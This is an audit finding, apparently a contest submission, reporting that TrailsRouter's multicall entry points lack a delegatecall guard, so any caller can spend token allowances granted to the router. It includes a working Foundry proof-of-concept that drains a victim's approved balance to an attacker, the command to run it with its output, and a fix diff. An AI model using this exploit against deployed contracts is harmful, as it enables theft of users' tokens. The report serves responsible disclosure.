<!-- box: Title -->

# `TrailsRouter.execute` has no delegatecall guard, so any caller spends every token allowance granted to the router

<!-- box: Asset / component -->
**Asset / component:** `TrailsRouter` (singleton router contract), `src/TrailsRouter.sol:59-100` (`execute`, `pullAndExecute`, `pullAmountAndExecute`), repository code-423n4/2025-11-sequence at commit 593987c.

<!-- box: Severity claimed -->
**Severity claimed:** High. The row this rests on: "Assets can be stolen/lost/compromised directly"; the test moves an approver's whole approved balance to an unrelated caller in one call.

<!-- box: Impact category -->
**Impact category:** Assets can be stolen/lost/compromised directly

<!-- box: Summary -->
## Summary
`execute`, `pullAndExecute` and `pullAmountAndExecute` on the deployed `TrailsRouter` carry no `onlyDelegatecall` modifier, and they delegatecall Multicall3 with caller-chosen calldata, so the router itself becomes `msg.sender` of every inner call. Anyone can therefore make the router call `transferFrom(victim, attacker, amount)` and take every token any address has approved to the router.

<!-- box: Vulnerability details -->
## Vulnerability details
The README's first router invariant is that "Router/RouterShim functions **execute only via `delegatecall`** from a Sequence v3 wallet context. Any direct call must revert via `onlyDelegatecall`." The sweep functions follow it (`sweep` at `src/TrailsRouter.sol:153` is declared `public payable onlyDelegatecall`), but the three multicall entry points do not:

```solidity
// src/TrailsRouter.sol:59-64
function execute(bytes calldata data) public payable returns (IMulticall3.Result[] memory returnResults) { // <- no onlyDelegatecall
    _validateRouterCall(data);
    (bool success, bytes memory returnData) = MULTICALL3.delegatecall(data); // <- runs in the router's own context
    if (!success) revert TargetCallFailed(returnData);
    return abi.decode(returnData, (IMulticall3.Result[]));
}
```

`pullAmountAndExecute` (`src/TrailsRouter.sol:85-100`) and `pullAndExecute` (`src/TrailsRouter.sol:67-82`) end in the same `MULTICALL3.delegatecall(data)` at line 97, also unguarded. `_validateRouterCall` (`src/TrailsRouter.sol:373-396`) checks only the `aggregate3Value` selector and `allowFailure == false`, never the targets or inner calldata.

Called directly, `address(this)` is the router, so every call Multicall3 issues comes from the router, and a token's `transferFrom(from, to, amount)` succeeds for any `from` that approved it.

<!-- box: Impact -->
## Impact
Any address with a non-zero allowance to the router loses the approved tokens to the first outside caller. In the test, a user approves the router for 1000e6 units of a 6-decimal token and holds 1000e6; an unrelated account calls `execute` once and ends with 1000e6 while the user ends with 0, which is 1000e6 / 1000e6 = 100% of the approved balance.

Precondition: an allowance to the router exists at rest, such as between the "prior approval" the interface asks for and the pull, or a leftover when the approval exceeds the amount pulled. No role is needed; the README lists no admin or owner roles.

Approving the router is not a user mistake: `src/interfaces/ITrailsRouter.sol:46` and `:56` say "Requires prior approval to this router."

<!-- box: Proof of concept -->
## Proof of concept
Steps, as the test runs them:
1. The user is minted 1000e6 tokens and calls `approve(router, 1000e6)`.
2. The attacker builds one `Call3Value` with target the token, `allowFailure: false`, and calldata `transferFrom(user, attacker, 1000e6)`.
3. The attacker calls `router.execute(aggregate3Value([...]))` directly.
4. The attacker holds 1000e6 and the user holds 0.

Mocks: the token is a plain OpenZeppelin ERC20 (`TestToken`) that stands in for USDC and follows the same ERC20 `transferFrom` allowance rule. Multicall3 is placed with `vm.etch` at the address the router hard-codes (`src/TrailsRouter.sol:27`); the etched code is a copy of the canonical `aggregate3Value` (mds1/multicall). The base `setUp` also deploys `MockBridge` and `MockDex` stand-ins for an external bridge and DEX, unused here. The router is the real contract.

The test (function renamed; it extends the base file `test/poc/TrailsPoCBase.sol`, whose `setUp` etches Multicall3 and deploys `router = new TrailsRouter()` and the token):

```solidity
// test/poc/RouterDirectCallPoC.t.sol
function test_directExecuteSpendsAllowanceGrantedToRouter() public {
    usdc.mint(user, 1000e6);
    vm.prank(user);
    usdc.approve(address(router), 1000e6);

    IMulticall3.Call3Value[] memory calls = new IMulticall3.Call3Value[](1);
    calls[0] = IMulticall3.Call3Value({
        target: address(usdc),
        allowFailure: false,
        value: 0,
        callData: abi.encodeCall(IERC20.transferFrom, (user, attacker, 1000e6))
    });

    vm.prank(attacker);
    router.execute(_mc(calls));

    assertEq(usdc.balanceOf(attacker), 1000e6, "allowance redirected to arbitrary caller");
    assertEq(usdc.balanceOf(user), 0);
}
```

Command, from the repository root:

```
forge test --match-path 'test/poc/RouterDirectCallPoC.t.sol' --match-test 'test_directExecuteSpendsAllowanceGrantedToRouter' -vv
```

Output (the test logs nothing beyond the pass line):

```
Ran 1 test for test/poc/RouterDirectCallPoC.t.sol:RouterDirectCallPoC
[PASS] test_directExecuteSpendsAllowanceGrantedToRouter() (gas: 301891)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 1.92ms (361.77µs CPU time)

Ran 1 test suite in 5.61ms (1.92ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

<!-- box: Recommended fix -->
## Recommended fix
Enforce the README invariant on the multicall entry points and have the shim delegatecall the router, so Multicall3 only runs with the wallet as `address(this)`. Untested. The wallet then already holds the funds, so the shim leg would use `execute` instead of the pull variants.

```diff
--- a/src/TrailsRouter.sol
+++ b/src/TrailsRouter.sol
@@ -59 +59 @@
-    function execute(bytes calldata data) public payable returns (IMulticall3.Result[] memory returnResults) {
+    function execute(bytes calldata data) public payable onlyDelegatecall returns (IMulticall3.Result[] memory returnResults) {
@@ -67,3 +67,4 @@
     function pullAndExecute(address token, bytes calldata data)
         public
         payable
+        onlyDelegatecall
@@ -85,3 +86,4 @@
     function pullAmountAndExecute(address token, uint256 amount, bytes calldata data)
         public
         payable
+        onlyDelegatecall
--- a/src/TrailsRouterShim.sol
+++ b/src/TrailsRouterShim.sol
@@ -75 +75 @@
-        (bool success, bytes memory ret) = ROUTER.call{value: callValue}(forwardData);
+        (bool success, bytes memory ret) = ROUTER.delegatecall(forwardData);
```

<!-- box: References -->
## References
- `src/TrailsRouter.sol:27`, `:59-100`, `:153`, `:373-396`
- `src/TrailsRouterShim.sol:74-80`
- `src/guards/DelegatecallGuard.sol:25-37`
- `src/interfaces/ITrailsRouter.sol:45-46`, `:55-56`
- Contest README, "Main invariants", Router/Shim invariants, first bullet
- Canonical Multicall3 source: https://github.com/mds1/multicall
